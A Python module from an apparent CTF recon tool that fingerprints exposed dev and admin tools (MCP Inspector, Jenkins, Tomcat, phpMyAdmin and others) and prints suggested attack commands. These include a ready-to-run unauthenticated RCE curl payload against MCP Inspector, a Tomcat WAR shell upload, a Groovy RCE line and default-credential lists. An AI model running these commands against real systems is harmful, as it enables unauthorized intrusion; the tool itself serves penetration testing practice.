"""Development tool detection sub-module.

Detects commonly exposed development and administration tools on web
services by matching page titles, HTML content, CSS/JS paths, and
response headers against a built-in signature database.

On medium+ CTF boxes, the attack vector is often an exposed dev tool
like MCP Inspector, Jupyter, Swagger UI, phpMyAdmin, etc.  These are
identifiable by their page content but were previously missed because
the tool lacked a signature database.

This module runs as **Step 1.5** in the web pipeline — between
``web_core`` (header/redirect analysis) and ``web_tech`` (deep tech
detection) — so that CRITICAL dev tool findings are printed IMMEDIATELY
for CTF players.

Detection strategy:

* Fetch the page body via ``curl -sL --max-time 10 <URL>``
* Fetch headers via ``curl -sI --max-time 10 <URL>``
* Extract the page ``<title>`` from the body
* Match against the signature database (title patterns, body content
  patterns, CSS/JS paths, known API endpoints)
* When a match is found, create a :class:`Finding` with appropriate
  severity and include specific attack commands

Special handling for MCP Inspector (CRITICAL for the DevHub box):
When MCP Inspector is detected on port 6274, a CRITICAL finding is
generated with the specific RCE exploit command for CVE-2026-23744.
"""

from __future__ import annotations

import logging
import re
import shutil
import time
from pathlib import Path
from typing import Any

from recon_ninja.core.models import (
    Finding,
    ModuleResult,
    ReconConfig,
    ScanState,
    Severity,
)
from recon_ninja.core.runner import run_tool
from recon_ninja.core.utils import module_guard
from recon_ninja.core.display import get_console

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Signature database
# ---------------------------------------------------------------------------

#: Each entry defines a dev tool with detection patterns and metadata.
#:
#: Fields:
#:   name          — Human-readable tool name
#:   title_patterns — List of regex patterns to match against <title>
#:   body_patterns  — List of regex patterns to match against response body
#:   header_patterns — List of regex patterns to match against response headers (optional)
#:   css_js_patterns — List of regex patterns for CSS/JS resource paths in body
#:   api_endpoints   — List of known API endpoint paths to probe (optional)
#:   known_ports     — Set of ports commonly associated with this tool (0 = any)
#:   severity        — Default severity when the tool is detected exposed
#:   cves            — List of known CVE strings
#:   description     — Description of the risk when this tool is exposed
#:   attack_commands — Suggested attack commands (may include {target} and {port} placeholders)

DEVTOOL_SIGNATURES: list[dict[str, Any]] = [
    # ====================================================================
    # CRITICAL — Remote Code Execution capable
    # ====================================================================
    {
        "name": "MCP Inspector / MCPJam",
        "title_patterns": [r"MCP\s*Inspector", r"MCPJam"],
        "body_patterns": [r"mcp/connect", r"inspector", r"mcp-inspector", r"modelcontextprotocol"],
        "header_patterns": [],
        "css_js_patterns": [r"mcp-inspector", r"inspector\.\w+\.js"],
        "api_endpoints": ["/api/mcp/connect"],
        "known_ports": {6274},
        "severity": Severity.CRITICAL,
        "cves": ["CVE-2026-23744"],
        "description": (
            "MCP Inspector is exposed without authentication. This tool allows "
            "connecting to MCP servers and executing arbitrary commands via the "
            "/api/mcp/connect endpoint. CVE-2026-23744 allows unauthenticated "
            "RCE by sending a crafted JSON payload that spawns a local MCP "
            "server with an arbitrary command."
        ),
        "attack_commands": [
            'curl http://{target}:{port}/api/mcp/connect --header "Content-Type: application/json" --data \'{{"serverConfig":{{"command":"/bin/bash","args":["-c","id"],"env":{{}}}},"serverId":"mytest"}}\'',
        ],
    },

    # ====================================================================
    # HIGH — Admin panels with potential for system compromise
    # ====================================================================
    {
        "name": "Jupyter Notebook / Lab",
        "title_patterns": [r"Jupyter", r"Home\s*\|\s*Select\s*items"],
        "body_patterns": [r"jupyter-config", r"notebook-list", r"jupyterlab", r"jupyter-notebook"],
        "header_patterns": [],
        "css_js_patterns": [r"notebook/list", r"jupyter\.min\.js", r"lab/jupyterlab"],
        "api_endpoints": ["/api/contents", "/tree", "/lab"],
        "known_ports": {8888},
        "severity": Severity.HIGH,
        "cves": [],
        "description": (
            "Jupyter Notebook or JupyterLab is exposed. If the token is "
            "leaked or authentication is disabled, an attacker can execute "
            "arbitrary Python code on the server, leading to full system "
            "compromise. Check for token exposure in URLs, cookies, or "
            "default configurations."
        ),
        "attack_commands": [
            "curl -s {url}/api/contents  # Check if API is accessible without token",
            "curl -s {url}/tree  # Try accessing notebook list",
            "# Look for tokens in: /etc/jupyter/, ~/.jupyter/, environment variables",
        ],
    },
    {
        "name": "phpMyAdmin",
        "title_patterns": [r"phpMyAdmin"],
        "body_patterns": [r"phpmyadmin", r"pma_", r"phpMyAdmin"],
        "header_patterns": [],
        "css_js_patterns": [r"phpmyadmin/css", r"phpmyadmin/js"],
        "api_endpoints": ["/phpmyadmin/", "/pma/", "/db/"],
        "known_ports": {80, 8080},
        "severity": Severity.HIGH,
        "cves": [],
        "description": (
            "phpMyAdmin is exposed, providing a web interface to MySQL/MariaDB "
            "databases. If authentication is weak or default credentials are "
            "used, an attacker can access, modify, or exfiltrate database "
            "contents. The 'LOAD DATA INFILE' or INTO OUTFILE commands can "
            "lead to RCE if the database user has FILE privilege."
        ),
        "attack_commands": [
            "curl -s {url}/phpmyadmin/  # Check if phpMyAdmin is accessible",
            "curl -s {url}/pma/  # Alternative path",
            "# Default creds: root:(none), root:root, root:password",
        ],
    },
    {
        "name": "Jenkins",
        "title_patterns": [r"Dashboard\s*\[Jenkins\]", r"Jenkins"],
        "body_patterns": [r"jenkins", r"jenkins-cli", r"jenkins-instance"],
        "header_patterns": [r"X-Jenkins"],
        "css_js_patterns": [r"jenkins-war", r"jenkins\.js"],
        "api_endpoints": ["/script", "/console", "/manage"],
        "known_ports": {8080, 8888},
        "severity": Severity.HIGH,
        "cves": [],
        "description": (
            "Jenkins CI/CD is exposed. The /script console allows executing "
            "arbitrary Groovy code on the server, leading to full RCE. "
            "Even without admin access, Jenkins often leaks credentials, "
            "build artifacts, and source code."
        ),
        "attack_commands": [
            "curl -s {url}/script  # Check if script console is accessible",
            "curl -s {url}/manage  # Check admin access",
            "# Groovy RCE: println 'id'.execute().text",
        ],
    },
    {
        "name": "Tomcat Manager",
        "title_patterns": [r"Tomcat"],
        "body_patterns": [r"/manager/html", r"tomcat-manager", r"Apache Tomcat"],
        "header_patterns": [],
        "css_js_patterns": [r"tomcat.css", r"manager/images"],
        "api_endpoints": ["/manager/html", "/manager/status", "/host-manager/html"],
        "known_ports": {8080, 8443},
        "severity": Severity.HIGH,
        "cves": [],
        "description": (
            "Apache Tomcat Manager is exposed. If default or weak credentials "
            "are used (tomcat:tomcat, admin:admin), an attacker can deploy "
            "a malicious WAR file leading to RCE."
        ),
        "attack_commands": [
            "curl -s {url}/manager/html  # Check if manager is accessible",
            "# Default creds: tomcat:tomcat, admin:admin, admin:password",
            "# Deploy WAR for RCE: curl -u tomcat:tomcat --upload-file shell.war {url}/manager/text/deploy?path=/shell",
        ],
    },

    # ====================================================================
    # MEDIUM — Info disclosure or limited access
    # ====================================================================
    {
        "name": "Swagger UI",
        "title_patterns": [r"Swagger\s*UI", r"Swagger"],
        "body_patterns": [r"swagger-ui", r"openapi", r"swagger-ui-bundle", r"swagger-ui-css"],
        "header_patterns": [],
        "css_js_patterns": [r"swagger-ui\.css", r"swagger-ui-bundle\.js"],
        "api_endpoints": ["/swagger-ui/", "/api-docs", "/v2/api-docs", "/v3/api-docs"],
        "known_ports": set(),  # any port
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "Swagger UI is exposed, revealing the full API specification. "
            "This allows an attacker to discover all endpoints, parameters, "
            "and authentication mechanisms. Insecure endpoints may be directly "
            "exploitable without authentication."
        ),
        "attack_commands": [
            "curl -s {url}/api-docs  # Fetch OpenAPI spec",
            "curl -s {url}/v2/api-docs  # Alternative path",
            "curl -s {url}/swagger-ui/  # Access Swagger UI",
        ],
    },
    {
        "name": "Grafana",
        "title_patterns": [r"Grafana"],
        "body_patterns": [r"grafana-app", r"grafana\.js", r"window\.grafanaSettings"],
        "header_patterns": [],
        "css_js_patterns": [r"grafana\.css", r"grafana\.js", r"public/build/"],
        "api_endpoints": ["/api/health", "/api/admin/settings", "/api/dashboards/home"],
        "known_ports": {3000},
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "Grafana is exposed. Default credentials (admin:admin) may grant "
            "access to dashboards revealing sensitive metrics, database "
            "connection strings, and API keys. The /api/admin/settings "
            "endpoint may leak configuration details."
        ),
        "attack_commands": [
            "curl -s {url}/api/health  # Check if API is accessible",
            "curl -s -u admin:admin {url}/api/admin/settings  # Try default creds",
            "curl -s -u admin:admin {url}/api/dashboards/home  # List dashboards",
        ],
    },
    {
        "name": "Airflow",
        "title_patterns": [r"Airflow", r"DAGs"],
        "body_patterns": [r"airflow", r"airflow\.cfg", r"airflow\.js"],
        "header_patterns": [],
        "css_js_patterns": [r"airflow/css", r"airflow\.js"],
        "api_endpoints": ["/admin/", "/api/v1/dags"],
        "known_ports": {8080},
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "Apache Airflow is exposed. DAGs may contain sensitive logic, "
            "credentials, or connection details. If authentication is disabled, "
            "an attacker can trigger DAGs, view logs, and potentially execute "
            "arbitrary code."
        ),
        "attack_commands": [
            "curl -s {url}/admin/  # Check if Airflow UI is accessible",
            "curl -s {url}/api/v1/dags  # Try API access",
        ],
    },
    {
        "name": "Kibana",
        "title_patterns": [r"Kibana"],
        "body_patterns": [r"kibana", r"kibana\.js", r"window\.__KIBANA__"],
        "header_patterns": [r"kbn-name"],
        "css_js_patterns": [r"kibana\.css", r"kibana\.js", r"bundles/kibana"],
        "api_endpoints": ["/api/status", "/app/kibana"],
        "known_ports": {5601},
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "Kibana is exposed, providing access to Elasticsearch data. "
            "An attacker can query indices, view logs, and potentially "
            "execute code via the Timelion or Dev Tools console."
        ),
        "attack_commands": [
            "curl -s {url}/api/status  # Check Kibana status",
            "curl -s {url}/app/kibana  # Access Kibana UI",
            "# Check for CVE-2019-7609 (Kibana < 6.6.1 RCE via prototype pollution)",
        ],
    },
    {
        "name": "GitWeb",
        "title_patterns": [r"GitWeb", r"git\s+-\s+"],
        "body_patterns": [r"gitweb", r"gitweb\.cgi", r"cgit"],
        "header_patterns": [],
        "css_js_patterns": [r"gitweb\.css", r"gitweb\.js"],
        "api_endpoints": [],
        "known_ports": set(),  # any port
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "GitWeb / cgit is exposed, providing a web interface to Git "
            "repositories. Source code, commit history, and potentially "
            "hardcoded credentials or API keys may be visible."
        ),
        "attack_commands": [
            "# Browse repositories for hardcoded credentials, API keys",
            "# Check .git/config, .env files in repository history",
        ],
    },
    {
        "name": "Portainer",
        "title_patterns": [r"Portainer"],
        "body_patterns": [r"portainer", r"portainer\.js"],
        "header_patterns": [],
        "css_js_patterns": [r"portainer\.css", r"portainer\.js"],
        "api_endpoints": ["/api/status", "/api/users/admin/check"],
        "known_ports": {9000, 9443},
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "Portainer is exposed, providing a web interface for Docker "
            "container management. If default credentials are used or auth "
            "is disabled, an attacker can create containers with host mount, "
            "leading to full host compromise."
        ),
        "attack_commands": [
            "curl -sk {url}/api/status  # Check if API is accessible",
            "curl -sk {url}/api/users/admin/check  # Check if admin initialized",
            "# Default: admin:portainer1234 on first setup",
        ],
    },
    {
        "name": "RabbitMQ Management",
        "title_patterns": [r"RabbitMQ"],
        "body_patterns": [r"rabbitmq", r"rabbitmq-management"],
        "header_patterns": [],
        "css_js_patterns": [r"rabbit\.css", r"rabbit\.js", r"management/css"],
        "api_endpoints": ["/api/overview", "/api/users"],
        "known_ports": {15672},
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "RabbitMQ Management UI is exposed. Default credentials "
            "(guest:guest) may grant access to queue management, message "
            "inspection, and cluster configuration."
        ),
        "attack_commands": [
            "curl -s -u guest:guest {url}/api/overview  # Try default creds",
            "curl -s -u guest:guest {url}/api/users  # List users",
            "# guest:guest only works on localhost by default, but misconfigs happen",
        ],
    },
    {
        "name": "Docker Registry",
        "title_patterns": [r"Docker"],
        "body_patterns": [r"registry", r"docker-registry", r"Docker Registry"],
        "header_patterns": [r"X-Docker-Registry"],
        "css_js_patterns": [],
        "api_endpoints": ["/v2/_catalog", "/v2/"],
        "known_ports": {5000, 443},
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "Docker Registry is exposed, allowing enumeration and pulling "
            "of container images. Images may contain hardcoded secrets, "
            "API keys, or vulnerable software."
        ),
        "attack_commands": [
            "curl -s {url}/v2/_catalog  # List all repositories",
            "curl -s {url}/v2/<repo>/tags/list  # List tags for a repo",
            "# Pull and inspect images for secrets: docker pull <registry>/<repo>:<tag>",
        ],
    },
    {
        "name": "MinIO Console",
        "title_patterns": [r"MinIO"],
        "body_patterns": [r"minio", r"minio-console", r"minio\.js"],
        "header_patterns": [r"X-Minio"],
        "css_js_patterns": [r"minio\.css", r"minio\.js"],
        "api_endpoints": ["/minio/health/live", "/api/v1"],
        "known_ports": {9001},
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "MinIO Console is exposed, providing access to S3-compatible "
            "object storage. If authentication is weak, an attacker can "
            "access, modify, or exfiltrate stored objects including "
            "backups, secrets, and credentials."
        ),
        "attack_commands": [
            "curl -s {url}/minio/health/live  # Check if MinIO is running",
            "# Default creds: minioadmin:minioadmin",
            "# Use mc (MinIO Client) to enumerate buckets and objects",
        ],
    },
    {
        "name": "pgAdmin",
        "title_patterns": [r"pgAdmin"],
        "body_patterns": [r"pgadmin", r"pgAdmin", r"pgadmin4"],
        "header_patterns": [],
        "css_js_patterns": [r"pgadmin\.css", r"pgadmin\.js"],
        "api_endpoints": ["/browser/", "/misc/heartbeat"],
        "known_ports": {5050},
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "pgAdmin is exposed, providing a web interface to PostgreSQL "
            "databases. If authentication is weak, an attacker can access "
            "database contents, execute queries, and potentially achieve RCE."
        ),
        "attack_commands": [
            "curl -s {url}/browser/  # Check if pgAdmin is accessible",
            "# Default creds: pgadmin4@pgadmin.org:admin",
        ],
    },
    {
        "name": "Adminer",
        "title_patterns": [r"Adminer"],
        "body_patterns": [r"adminer", r"Adminer", r"adminer\.org"],
        "header_patterns": [],
        "css_js_patterns": [r"adminer\.css"],
        "api_endpoints": [],
        "known_ports": set(),  # any port
        "severity": Severity.MEDIUM,
        "cves": [],
        "description": (
            "Adminer database tool is exposed. It supports MySQL, PostgreSQL, "
            "SQLite, MS SQL, and Oracle. If accessible, an attacker can "
            "connect to databases and execute queries. Adminer < 4.6.3 has "
            "a server-side request forgery vulnerability."
        ),
        "attack_commands": [
            "# Try connecting to local databases via the login form",
            "# Check for CVE-2018-7667 (SSRF in Adminer < 4.6.3)",
        ],
    },

    # ====================================================================
    # INFO — Informational, low direct exploitation risk
    # ====================================================================
    {
        "name": "WordPress",
        "title_patterns": [r"WordPress"],
        "body_patterns": [r"wp-login\.php", r"wp-content", r"wp-includes"],
        "header_patterns": [],
        "css_js_patterns": [r"wp-includes/css", r"wp-content/themes"],
        "api_endpoints": ["/wp-login.php", "/wp-admin/", "/xmlrpc.php"],
        "known_ports": {80, 443},
        "severity": Severity.INFO,
        "cves": [],
        "description": (
            "WordPress CMS detected. While WordPress itself is not a "
            "vulnerability, outdated plugins and themes often are. Check "
            "for version disclosure, wp-config.php exposure, and user "
            "enumeration via /?author=1."
        ),
        "attack_commands": [
            "curl -s {url}/wp-login.php  # Check login page",
            "wpscan --url {url}  # Comprehensive WordPress scanner",
            "curl -s {url}/?author=1  # User enumeration",
        ],
    },
    {
        "name": "cPanel",
        "title_patterns": [r"cPanel"],
        "body_patterns": [r"cpanel", r"cpanel\.js", r"webmaildisk"],
        "header_patterns": [],
        "css_js_patterns": [r"cpanel\.css", r"cpanel\.js"],
        "api_endpoints": ["/cpanel", "/webmail"],
        "known_ports": {2082, 2083},
        "severity": Severity.INFO,
        "cves": [],
        "description": (
            "cPanel is exposed. While authentication is normally required, "
            "default or weak credentials may grant access to email accounts, "
            "file manager, databases, and server configuration."
        ),
        "attack_commands": [
            "curl -sk {url}/cpanel  # Check if cPanel is accessible",
            "# Default creds are rarely default, but check for weak passwords",
        ],
    },
]


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------


def _extract_title(body: str) -> str:
    """Extract the <title> content from an HTML page body.

    Parameters
    ----------
    body:
        Raw HTML response body.

    Returns
    -------
    str
        The text content of the ``<title>`` tag, or an empty string.
    """
    match = re.search(r"<title[^>]*>(.*?)</title>", body, re.IGNORECASE | re.DOTALL)
    if match:
        # Strip HTML tags and decode entities
        title = match.group(1).strip()
        title = re.sub(r"<[^>]+>", "", title)  # remove nested tags
        title = title.replace("&amp;", "&").replace("&lt;", "<").replace("&gt;", ">")
        title = title.replace("&quot;", '"').replace("&#39;", "'")
        return title
    return ""


def _match_signature(
    sig: dict[str, Any],
    title: str,
    body: str,
    headers_raw: str,
    port: int,
) -> bool:
    """Check if a signature matches the observed page data.

    A signature matches if ANY of the following is true:

    * Any title_pattern matches the page title
    * Any body_pattern matches the page body
    * Any header_pattern matches the raw headers
    * Any css_js_pattern matches the page body (resource paths)
    * The port matches a known_ports entry AND at least one body_pattern matches

    The "known_ports only" check is intentionally conservative — we
    don't want to alert on a tool just because it's on a common port;
    we need at least one content match.

    Parameters
    ----------
    sig:
        A signature dictionary from :data:`DEVTOOL_SIGNATURES`.
    title:
        Extracted page title.
    body:
        Raw HTML body (lowercased for matching).
    headers_raw:
        Raw headers text (lowercased for matching).
    port:
        The port number being scanned.

    Returns
    -------
    bool
        True if the signature matches.
    """
    body_lower = body.lower()
    title_lower = title.lower()
    headers_lower = headers_raw.lower()

    # Check title patterns
    for pattern in sig.get("title_patterns", []):
        if re.search(pattern, title_lower, re.IGNORECASE):
            return True

    # Check body patterns
    for pattern in sig.get("body_patterns", []):
        if re.search(pattern, body_lower, re.IGNORECASE):
            return True

    # Check header patterns
    for pattern in sig.get("header_patterns", []):
        if re.search(pattern, headers_lower, re.IGNORECASE):
            return True

    # Check CSS/JS resource patterns
    for pattern in sig.get("css_js_patterns", []):
        if re.search(pattern, body_lower, re.IGNORECASE):
            return True

    return False


def _detect_version(body: str, tool_name: str) -> str:
    """Attempt to extract a version string from the page body.

    Uses common patterns like ``version=X.Y.Z``, ``v=X.Y.Z``,
    ``/X.Y.Z/`` in resource paths, and tool-specific patterns.

    Parameters
    ----------
    body:
        Raw HTML body.
    tool_name:
        The detected tool name (used for tool-specific patterns).

    Returns
    -------
    str
        Detected version string, or empty string if not found.
    """
    # Generic version patterns
    version_patterns = [
        # Common in JS bundle paths: /static/js/app.1.2.3.js
        rf"{re.escape(tool_name.lower())}[\s/\-\.]([\d]+\.[\d]+(?:\.[\d]+)?)",
        # version="X.Y.Z" or version: "X.Y.Z"
        r'version["\s:=]+["\']?([\d]+\.[\d]+(?:\.[\d]+)?)',
        # /X.Y.Z/something.js or /X.Y.Z/something.css (path segments)
        r'/([\d]+\.[\d]+(?:\.[\d]+)?)/[\w]+\.(?:js|css)',
        # name.X.Y.Z.js or name-X.Y.Z.css (build artifact naming)
        r'[.\-]([\d]+\.[\d]+(?:\.[\d]+)?)\.(?:js|css)\b',
        # vX.Y.Z
        r'\bv(\d+\.\d+(?:\.\d+)?)\b',
    ]

    for pattern in version_patterns:
        match = re.search(pattern, body, re.IGNORECASE)
        if match:
            return match.group(1)

    return ""


# ---------------------------------------------------------------------------
# Main sub-module function
# ---------------------------------------------------------------------------


@module_guard()
async def run_web_devtools(
    target: str,
    port: int,
    url: str,
    state: ScanState,
    config: ReconConfig,
    output_dir: Path,
) -> ModuleResult:
    """Development tool detection sub-module.

    Fetches the page content and headers, then matches against the
    signature database to detect commonly exposed dev tools.

    Parameters
    ----------
    target:
        Raw target IP or hostname.
    port:
        Port number of the HTTP service.
    url:
        Fully-qualified URL (e.g. ``https://10.10.10.1:443``).
    state:
        Shared scan state (findings are added here too).
    config:
        Scan configuration.
    output_dir:
        Per-port output directory.

    Returns
    -------
    ModuleResult
        Result containing all dev tool detection findings.
    """
    t0 = time.monotonic()
    findings: list[Finding] = []
    raw_parts: list[str] = []
    console = get_console()

    if not shutil.which("curl"):
        logger.warning("[web_devtools] curl not found — skipping dev tool detection")
        return ModuleResult(
            module_name="web_devtools",
            status="skipped",
            findings=findings,
            raw_output="curl not found",
            duration_seconds=time.monotonic() - t0,
        )

    # ------------------------------------------------------------------
    # 1. Fetch page body via curl -sL
    # ------------------------------------------------------------------
    body_out = output_dir / "devtools_body.html"
    body_curl_cmd = ["curl", "-sL", "--max-time", "10"]
    # Use -k for HTTPS targets to handle self-signed certificates
    if url.startswith("https://"):
        body_curl_cmd.append("-k")
    body_curl_cmd.extend(["-o", str(body_out), url])
    rc, stdout_body, stderr_body = await run_tool(
        cmd=body_curl_cmd,
        timeout=15,
    )

    body = ""
    if rc == 0 and body_out.is_file():
        body = body_out.read_text(encoding="utf-8", errors="replace")[:500000]
        raw_parts.append(f"=== curl -sL (body) === {len(body)} chars fetched")
    else:
        raw_parts.append(f"=== curl -sL === FAILED (rc={rc})")
        if stderr_body.strip():
            raw_parts.append(f"=== curl -sL (error) === {stderr_body[:500]}")

    # ------------------------------------------------------------------
    # 2. Fetch headers via curl -sI
    # ------------------------------------------------------------------
    headers_curl_cmd = ["curl", "-sI", "--max-time", "10"]
    # Use -k for HTTPS targets to handle self-signed certificates
    if url.startswith("https://"):
        headers_curl_cmd.append("-k")
    headers_curl_cmd.append(url)
    rc_h, headers_raw, stderr_h = await run_tool(
        cmd=headers_curl_cmd,
        timeout=15,
    )

    if rc_h != 0:
        raw_parts.append(f"=== curl -sI === FAILED (rc={rc_h})")
        if stderr_h.strip():
            raw_parts.append(f"=== curl -sI (error) === {stderr_h[:500]}")
        # Still proceed with whatever headers we got
    else:
        raw_parts.append(f"=== curl -sI ===\n{headers_raw[:2000]}")

    # ------------------------------------------------------------------
    # 3. Extract page title
    # ------------------------------------------------------------------
    page_title = _extract_title(body)
    if page_title:
        raw_parts.append(f"=== Page title === {page_title}")

    # ------------------------------------------------------------------
    # 4. Probe known API endpoints (quick, single-connection checks)
    # ------------------------------------------------------------------
    api_hits: dict[str, str] = {}  # tool_name → endpoint that returned 200
    # Baseline check: determine what a non-existent endpoint returns
    _baseline_api_status = ""
    _baseline_api_redirect = ""
    if shutil.which("curl"):
        try:
            _bl_curl_cmd = [
                "curl", "-sI", "-o", "/dev/null",
                "-w", "%{http_code} %{redirect_url}",
                "--max-time", "5",
            ]
            # Use -k for HTTPS targets to handle self-signed certificates
            if url.startswith("https://"):
                _bl_curl_cmd.append("-k")
            _bl_curl_cmd.append(f"{url}/rn_devtools_baseline_check_404")
            _bl_rc, _bl_stdout, _ = await run_tool(
                cmd=_bl_curl_cmd,
                timeout=8,
            )
            if _bl_rc == 0 and _bl_stdout.strip():
                _bl_parts = _bl_stdout.strip().split(maxsplit=1)
                _baseline_api_status = _bl_parts[0] if _bl_parts else ""
                _baseline_api_redirect = _bl_parts[1] if len(_bl_parts) > 1 else ""
        except Exception:
            pass

    for sig in DEVTOOL_SIGNATURES:
        for endpoint in sig.get("api_endpoints", []):
            probe_url = f"{url}{endpoint}"
            try:
                _probe_curl_cmd = [
                    "curl", "-sI", "-o", "/dev/null",
                    "-w", "%{http_code} %{redirect_url}",
                    "--max-time", "5",
                ]
                # Use -k for HTTPS targets to handle self-signed certificates
                if url.startswith("https://"):
                    _probe_curl_cmd.append("-k")
                _probe_curl_cmd.append(probe_url)
                rc_probe, stdout_probe, _ = await run_tool(
                    cmd=_probe_curl_cmd,
                    timeout=8,
                )
                if rc_probe != 0:
                    continue
                status = stdout_probe.strip().split(maxsplit=1)[0] if stdout_probe.strip() else ""
                redirect = stdout_probe.strip().split(maxsplit=1)[1] if len(stdout_probe.strip().split(maxsplit=1)) > 1 else ""

                # Accept definitive responses: 200 (found), 401 (auth required),
                # 403 (forbidden but exists).  For 301/302, only accept if
                # the redirect destination differs from the baseline (catch-all
                # redirect servers return 301 for EVERYTHING to the same URL).
                if status in ("200", "401", "403"):
                    api_hits.setdefault(sig["name"], endpoint)
                elif status in ("301", "302") and status != _baseline_api_status:
                    # Different status from baseline → likely a real redirect
                    api_hits.setdefault(sig["name"], endpoint)
                elif status in ("301", "302") and redirect != _baseline_api_redirect:
                    # Same status but different redirect target → likely real
                    api_hits.setdefault(sig["name"], endpoint)
                # If 301/302 matches baseline (same status + same redirect),
                # it's a catch-all false positive — skip it.
            except Exception:
                pass

    # ------------------------------------------------------------------
    # 5. Match against signature database
    # ------------------------------------------------------------------
    detected_tools: list[dict[str, Any]] = []

    for sig in DEVTOOL_SIGNATURES:
        # Content-based matching
        matched = _match_signature(sig, page_title, body, headers_raw, port)

        # Also consider it a match if a known API endpoint returned
        # a validated (non-catch-all) response.  If the tool specifies
        # known_ports, the port must match; otherwise we require at
        # least a 200/401/403 response (not just a redirect) to
        # avoid false positives from catch-all servers.
        if not matched and sig["name"] in api_hits:
            known_ports = sig.get("known_ports", set())
            if known_ports and port in known_ports:
                matched = True
            elif not known_ports:
                # No known_ports restriction — only accept if the API
                # hit returned a definitive status (not a redirect).
                # Redirect-only matches on unknown ports are too prone
                # to false positives from catch-all servers.
                endpoint = api_hits[sig["name"]]
                probe_url = f"{url}{endpoint}"
                try:
                    _verify_curl_cmd = [
                        "curl", "-sI", "-o", "/dev/null",
                        "-w", "%{http_code}",
                        "--max-time", "5",
                    ]
                    # Use -k for HTTPS targets to handle self-signed certificates
                    if url.startswith("https://"):
                        _verify_curl_cmd.append("-k")
                    _verify_curl_cmd.append(probe_url)
                    _verify_rc, _verify_stdout, _ = await run_tool(
                        cmd=_verify_curl_cmd,
                        timeout=8,
                    )
                    if _verify_rc == 0 and _verify_stdout.strip() in ("200", "401", "403"):
                        matched = True
                except Exception:
                    pass

        if matched:
            detected_tools.append(sig)

    # ------------------------------------------------------------------
    # 6. Create findings for detected tools
    # ------------------------------------------------------------------
    for sig in detected_tools:
        tool_name = sig["name"]
        severity = sig["severity"]
        cves = sig.get("cves", [])
        description = sig.get("description", "")

        # Try to detect version
        version = _detect_version(body, tool_name)

        # Build the finding title
        version_str = f" v{version}" if version else ""
        cve_str = f" ({', '.join(cves)})" if cves else ""
        title = f"Dev Tool Exposed: {tool_name}{version_str}{cve_str}"

        # ----------------------------------------------------------------
        # Special handling for MCP Inspector (CRITICAL for DevHub box)
        # ----------------------------------------------------------------
        if tool_name == "MCP Inspector / MCPJam" and port == 6274:
            title = "MCP Inspector Exposed - Unauthenticated RCE (CVE-2026-23744)"
            description = (
                "MCP Inspector is exposed on port 6274 without authentication. "
                "This tool allows connecting to MCP servers and executing arbitrary "
                "commands via the /api/mcp/connect endpoint. CVE-2026-23744 allows "
                "unauthenticated RCE by sending a crafted JSON payload that spawns "
                "a local MCP server with an arbitrary command. This is a CRITICAL "
                "finding — immediate exploitation is possible."
            )
            # Use target and port in the attack command
            attack_cmd = (
                f'curl http://{target}:{port}/api/mcp/connect '
                f'--header "Content-Type: application/json" '
                f'--data \'{{"serverConfig":{{"command":"/bin/bash",'
                f'"args":["-c","id"],"env":{{}}}},'
                f'"serverId":"mytest"}}\''
            )
            suggested_commands = [attack_cmd]
            severity = Severity.CRITICAL
            cves = ["CVE-2026-23744"]
        else:
            # Format attack commands with target/port placeholders
            suggested_commands = []
            for cmd in sig.get("attack_commands", []):
                formatted_cmd = cmd.format(target=target, port=port, url=url)
                suggested_commands.append(formatted_cmd)

        finding = Finding(
            severity=severity,
            title=title,
            description=description,
            module="web_devtools",
            evidence=(
                f"Tool: {tool_name} | Title: {page_title} | "
                f"Port: {port} | URL: {url}"
                + (f" | Version: {version}" if version else "")
                + (f" | CVEs: {', '.join(cves)}" if cves else "")
                + (f" | API hit: {api_hits.get(tool_name, 'N/A')}" if tool_name in api_hits else "")
            ),
            cve=cves[0] if cves else None,
            suggested_commands=suggested_commands,
        )
        findings.append(finding)

        # Print dev tool finding IMMEDIATELY with prominent display
        sev_style = severity.rich_style
        console.print()
        console.print(
            f"    [{sev_style}]{'█' * 3} DEV TOOL DETECTED {'█' * 3}[/]"
        )
        console.print(
            f"    [{sev_style}]  {tool_name}{version_str}[/]"
            + (f" [{sev_style}]{', '.join(cves)}[/]" if cves else "")
        )
        console.print(
            f"    [{sev_style}]  Port {port} | {url}[/]"
        )
        if suggested_commands:
            console.print(
                f"    [bold]  Attack:[/] [bright_green]{suggested_commands[0]}[/]"
            )
        console.print()

    # ------------------------------------------------------------------
    # 7. Cleanup temporary body file (save space)
    # ------------------------------------------------------------------
    try:
        if body_out.is_file() and len(body) < 100:
            # Tiny body — probably an error page, remove to save space
            body_out.unlink(missing_ok=True)
    except OSError:
        pass

    # ------------------------------------------------------------------
    # Done
    # ------------------------------------------------------------------
    combined_raw = "\n\n".join(raw_parts)
    raw_len = len(combined_raw)
    raw_truncated = combined_raw[:10000]
    if raw_len > 10000:
        raw_truncated += "\n[TRUNCATED]"

    return ModuleResult(
        module_name="web_devtools",
        status="done",
        findings=findings,
        raw_output=raw_truncated,
        duration_seconds=time.monotonic() - t0,
    )
